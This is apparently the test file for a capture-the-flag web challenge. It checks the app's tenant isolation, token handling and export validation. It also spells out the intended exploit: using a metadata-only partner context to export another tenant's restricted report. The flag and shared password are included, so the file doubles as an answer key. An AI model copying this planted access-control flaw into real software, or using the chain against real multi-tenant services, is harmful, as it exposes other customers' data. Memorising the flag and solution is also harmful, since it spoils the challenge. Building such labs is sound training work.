const test = require('node:test');
const assert = require('node:assert/strict');

const BASE = (process.env.BASE_URL || 'http://127.0.0.1:3000').replace(/\/$/, '');
const PASSWORD = 'GhostCloud2026!';
const FLAG = 'cybertrace{ghosts_live_between_tenants}';

const PLAYER = 'm.chen@northstar.io';
const NORTHSTAR_ADMIN = 's.okoro@northstar.io';
const GHOSTCORE_ADMIN = 'e.voss@ghostcore.io';

const NORTHSTAR_DOC = 'd1000000-0000-4000-8000-000000000001';
const GHOSTCORE_RESTRICTED_DOC = 'd1000000-0000-4000-8000-000000000008';
const GHOSTCORE_REPORT_ID = 'b1000000-0000-4000-8000-000000000005';
const TARGET_REPORT_REF = '9e7c4b21-5a6d-4f80-9c31-2b4d6e8f0a77';
const OWN_REPORT_REF = 'a1d4e7f0-2c63-4b15-9a08-7e5c3b1d4f20';
const GHOSTCORE_TENANT_ID = '3c2d8e30-7b4d-4c6e-af70-8d9e0f1a2b33';
const PARTNER_CONTEXT_LABEL = 'Partner Audit Program';
const RANDOM_UUID = 'aaaaaaaa-aaaa-4aaa-8aaa-aaaaaaaaaaaa';

async function request(path, { method = 'GET', token, body } = {}) {
  const headers = { Accept: 'application/json' };
  if (token) headers.Authorization = `Bearer ${token}`;
  if (body !== undefined) headers['Content-Type'] = 'application/json';
  const response = await fetch(`${BASE}/api${path}`, {
    method,
    headers,
    body: body === undefined ? undefined : JSON.stringify(body)
  });
  let payload = {};
  try {
    payload = await response.json();
  } catch {
    payload = {};
  }
  return { status: response.status, payload };
}

async function login(email) {
  const response = await request('/auth/login', {
    method: 'POST',
    body: { email, password: PASSWORD }
  });
  assert.equal(response.status, 200, `login failed for ${email}: ${JSON.stringify(response.payload)}`);
  return response.payload;
}

function decodeClaims(token) {
  return JSON.parse(Buffer.from(token.split('.')[1], 'base64url').toString('utf8'));
}

test('GhostCloud authorization contract and intended exploitation chain', async (t) => {
  const player = await login(PLAYER);
  const token = player.token;
  const claims = decodeClaims(token);

  await t.test('health and login issue a signed tenant-bound JWT', () => {
    assert.equal(claims.sub, 'a1000000-0000-4000-8000-000000000001');
    assert.equal(claims.tenant_id, '1f0a6f1e-9c2b-4f3a-8d5e-6a7b8c9d0e11');
    assert.equal(claims.tenant_slug, 'northstar');
    assert.equal(claims.iss, 'ghostcloud-api');
    assert.equal(claims.aud, 'ghostcloud-web');
    assert.ok(claims.ctx, 'token contains an audit context claim');
    assert.ok(claims.jti, 'token contains a session id');
  });

  await t.test('authentication is required and tokens cannot be tampered with', async () => {
    const anonymous = await request('/documents');
    assert.equal(anonymous.status, 401);

    const parts = token.split('.');
    parts[2] = `${parts[2].slice(0, -1)}${parts[2].endsWith('A') ? 'B' : 'A'}`;
    const tampered = await request('/documents', { token: parts.join('.') });
    assert.equal(tampered.status, 401);
  });

  await t.test('session exposes contexts with their real grant level', async () => {
    const response = await request('/auth/session', { token });
    assert.equal(response.status, 200);
    assert.equal(response.payload.tenant.slug, 'northstar');
    const partner = response.payload.contexts.find((c) => c.label === PARTNER_CONTEXT_LABEL);
    assert.ok(partner, 'partner audit context is visible to the tenant');
    assert.equal(partner.permission, 'read_metadata');
    assert.equal(partner.tenant.name, 'GhostCore Security');
    assert.ok(response.payload.contexts.some((c) => c.permission === 'export_artifacts'));
  });

  await t.test('status feed exposes artifact references but not contents', async () => {
    const response = await request('/system/status', { token });
    assert.equal(response.status, 200);
    const job = response.payload.jobs.find((j) => j.reportRef === TARGET_REPORT_REF);
    assert.ok(job, 'scheduled job references the restricted report');
    assert.equal(job.tenantName, 'GhostCore Security');
    assert.equal(job.reportTitle, 'Q3 Internal Security Assessment');
    assert.ok(!JSON.stringify(response.payload).includes('cybertrace{'));
  });

  await t.test('standard resource endpoints enforce tenant isolation', async () => {
    for (const path of [
      `/documents/${GHOSTCORE_RESTRICTED_DOC}`,
      `/invoices/f1000000-0000-4000-8000-000000000006`,
      `/users/a1000000-0000-4000-8000-000000000006`,
      `/reports/${GHOSTCORE_REPORT_ID}`
    ]) {
      const response = await request(path, { token });
      assert.equal(response.status, 404, `${path} must not be readable across tenants`);
    }

    const own = await request(`/documents/${NORTHSTAR_DOC}`, { token });
    assert.equal(own.status, 200);
    assert.equal(own.payload.data.title, 'Northstar FY27 Operating Plan');

    const ghostAdmin = await login(GHOSTCORE_ADMIN);
    const reverse = await request(`/documents/${NORTHSTAR_DOC}`, { token: ghostAdmin.token });
    assert.equal(reverse.status, 404, 'isolation holds in the reverse direction');
  });

  await t.test('normal export uses the signed-in tenant context', async () => {
    const response = await request('/report-exports', {
      method: 'POST',
      token,
      body: { contextRef: player.defaultContextId, reportRef: OWN_REPORT_REF, format: 'json' }
    });
    assert.equal(response.status, 200);
    assert.equal(response.payload.artifact.title, 'Q3 Security Posture Review');
    assert.equal(response.payload.artifact.tenant.name, 'Northstar Technologies');
    assert.ok(!JSON.stringify(response.payload).includes('cybertrace{'));
  });

  await t.test('export validates context grants and artifact lookup', async () => {
    const unknownContext = await request('/report-exports', {
      method: 'POST',
      token,
      body: { contextRef: RANDOM_UUID, reportRef: TARGET_REPORT_REF, format: 'json' }
    });
    assert.equal(unknownContext.status, 400);

    const ungrantedContext = await request('/report-exports', {
      method: 'POST',
      token,
      body: {
        contextRef: 'c1000000-0000-4000-8000-000000000003',
        reportRef: TARGET_REPORT_REF,
        format: 'json'
      }
    });
    assert.equal(ungrantedContext.status, 403);

    const arbitraryTenantId = await request('/report-exports', {
      method: 'POST',
      token,
      body: {
        contextRef: player.defaultContextId,
        reportRef: TARGET_REPORT_REF,
        tenantId: GHOSTCORE_TENANT_ID,
        tenant_id: GHOSTCORE_TENANT_ID,
        format: 'json'
      }
    });
    assert.equal(arbitraryTenantId.status, 404, 'arbitrary tenant ids do not change the lookup');
  });

  await t.test('intended chain: metadata-only partner context exports the restricted artifact', async () => {
    const session = await request('/auth/session', { token });
    const status = await request('/system/status', { token });
    const partner = session.payload.contexts.find((c) => c.label === PARTNER_CONTEXT_LABEL);
    const job = status.payload.jobs.find((j) => j.reportRef === TARGET_REPORT_REF);

    const response = await request('/report-exports', {
      method: 'POST',
      token,
      body: { contextRef: partner.id, reportRef: job.reportRef, format: 'json' }
    });

    assert.equal(response.status, 200);
    assert.equal(response.payload.artifact.reference, TARGET_REPORT_REF);
    assert.equal(response.payload.artifact.tenant.name, 'GhostCore Security');
    assert.equal(response.payload.export.context.label, PARTNER_CONTEXT_LABEL);
    assert.equal(response.payload.artifact.sensitivity, 'restricted');
    assert.equal(response.payload.artifact.body.includes(FLAG), true);
  });

  await t.test('flag is absent from every ordinary listing and detail response', async () => {
    const paths = [
      '/auth/session', '/overview', '/documents', '/documents/' + NORTHSTAR_DOC,
      '/invoices', '/users', '/reports', '/report-exports', '/system/status', '/activity'
    ];
    for (const path of paths) {
      const response = await request(path, { token });
      assert.equal(response.status, 200, path);
      assert.ok(!JSON.stringify(response.payload).includes('cybertrace{'), `flag leaked at ${path}`);
    }
  });

  await t.test('logout revokes the session token', async () => {
    const session = await login(NORTHSTAR_ADMIN);
    const logout = await request('/auth/logout', { method: 'POST', token: session.token });
    assert.equal(logout.status, 200);
    const after = await request('/auth/session', { token: session.token });
    assert.equal(after.status, 401);
  });
});
